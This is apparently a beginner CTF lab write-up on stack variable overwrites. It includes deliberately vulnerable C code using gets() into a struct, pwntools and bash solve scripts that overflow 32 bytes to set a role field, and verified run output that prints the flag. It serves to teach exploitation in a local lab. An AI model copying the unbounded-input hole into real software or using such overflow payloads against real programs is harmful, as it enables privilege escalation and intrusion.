# Stack variable overwrite

> **Category:** PWN · Stack · **Difficulty:** Beginner · **Owner:** P3 · **Lab demo:** `solves/s02_variable_overwrite.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [ret2win (stack overflow to a win function)](../ret2win/README.md) · [Integer overflow and signedness bugs](../integer-overflow/README.md)
> **Practice first:** exercise P02 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** The overflow does not need to reach the return address: it only changes a neighbouring variable (`is_admin`, `role`, a password, a function pointer).
- **Objective:** Set the variable to the value the check wants.
- **Concepts:** Memory layout of locals and structs, endianness.
- **Typical difficulty:** Beginner.

## Recognition

- A check like `if (role == 0xc0ffee)` on a variable you never control directly.
- Unbounded input into a buffer declared next to that variable.
- Output that prints the variable (`role = 0x00000001`) and changes when you send long input.

## Prerequisites

- Struct fields are stored in declaration order; locals' order is chosen by the compiler (check in the disassembly).
- `p32` for 4-byte ints, little-endian.

## Tools

| Tool | When / why | Key command |
|---|---|---|
| objdump / Ghidra | Read vuln(): buffer size, input call, win() | `objdump -d -M intel ./chall \| less` |
| gdb + pwndbg/GEF | See registers/stack at the crash, check offsets | `gdb ./chall` → `cyclic 200` → `r` → `cyclic -l $rsp` |
| pwntools | Talk to the process/server, pack addresses, find gadgets | `from pwn import *; p64(addr); process('./chall')` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)
- `challenges/pwn/scripts/find_offset.py ./chall` (static) or `--cyclic` (crash + core file)

## Solving workflow

1. Find the target variable and its address/offset (struct layout or `[rbp-X]` in disassembly).
2. Distance = variable offset − buffer offset.
3. Payload = padding + packed value (`p32(0xc0ffee)`).
4. Check the printed value; adjust the padding.

## Worked example (verified in the local lab)

`struct account { char username[32]; unsigned int role; }`: `gets()` into `username` can overwrite `role`.

Challenge files (`public/02/`): `02_variable_overwrite.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/02_variable_overwrite.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/02_variable_overwrite.c`_

```c
#define WITH_FLAG_FUNCTION
#include "common.h"
/* Overwrite a neighbouring variable: the struct fixes the memory order. */
struct account { char username[32]; unsigned int role; };

int main(void) {
    setup();
    struct account acc;
    acc.role = 0x1;                     /* 1 = guest */
    printf("Username: ");
    gets(acc.username);
    printf("role = 0x%08x\n", acc.role);
    if (acc.role == 0xc0ffee) { puts("Welcome, admin."); print_flag(); }
    else puts("Guests can't see the flag.");
    return 0;
}
```
<!-- END lab-source src/02_variable_overwrite.c -->

<!-- BEGIN demo-code s02 -->
_File: `challenges/pwn/scripts/lab/solves/s02_variable_overwrite.py`_

```python
"""02 Variable overwrite: username[32] is followed by `role`; write past the end to set role = 0xc0ffee."""
from common import start, step, show, done, find_flag
from pwn import p32

step("struct account { char username[32]; unsigned int role; }  ->  role starts at byte 32")
payload = b"A" * 32 + p32(0xc0ffee)
show("payload", payload)
_, io = start("02")
io.sendlineafter(b"Username: ", payload)
out = io.recvall(timeout=3)
show("program output", out.decode(errors="replace"))
done(find_flag(out))
```
<!-- END demo-code s02 -->

Output of the verified run:

<!-- BEGIN demo-output s02 -->
```text
$ python3 solves/s02_variable_overwrite.py
[*] struct account { char username[32]; unsigned int role; }  ->  role starts at byte 32
    payload: b'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\xee\xff\xc0\x00'
    program output: role = 0x00c0ffee
Welcome, admin.
FLAG{neighbours_share_memory}
[+] FLAG: FLAG{neighbours_share_memory}
```
<!-- END demo-output s02 -->

**Why it works:** byte 32 onward of the input lands in `role`, and `p32` writes 0xc0ffee in little-endian order.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s02 -->
_File: `challenges/pwn/scripts/lab/solves/s02_variable_overwrite.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 02 Variable overwrite from a Kali terminal: 32 bytes of name, then 0xc0ffee little-endian (printf escapes).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
cd ../public/02
printf 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\xee\xff\xc0\x00\n' | ./chall | tee /tmp/o02
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o02 | head -1)"
```
<!-- END demo-kali s02 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s02 -->
```text
$ bash solves/s02_variable_overwrite.sh
Username: role = 0x00c0ffee
Welcome, admin.
FLAG{neighbours_share_memory}

[+] FLAG: FLAG{neighbours_share_memory}
```
<!-- END demo-kali-output s02 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Writing the value as text (`"c0ffee"`) instead of bytes.
- Null byte or newline inside the value when the input function stops on it.

### Advanced techniques and variations

- Overwriting a function pointer (→ win) or a length variable (→ bigger overflow).
- Off-by-one: a single byte overwrite (often a terminating NUL) is enough.

## Quick reference

| Clue / situation | First action |
|---|---|
| Check on a variable you can't set | Overflow into it |
| Printed value changes with long input | Measure the distance |
